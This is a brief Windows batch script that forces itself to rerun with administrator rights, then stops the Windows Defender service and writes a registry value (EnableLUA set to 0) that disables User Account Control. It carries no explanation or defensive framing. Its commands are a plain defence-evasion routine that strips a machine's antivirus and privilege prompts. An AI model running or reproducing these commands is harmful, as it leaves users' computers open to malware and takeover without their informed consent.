@echo off
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -command "Start-Process '%~f0' -Verb RunAs"
    exit
)


pause

sc stop WinDefend
timeout /t 1 /nobreak >nul
reg.exe ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA /t REG_DWORD /d 0 /f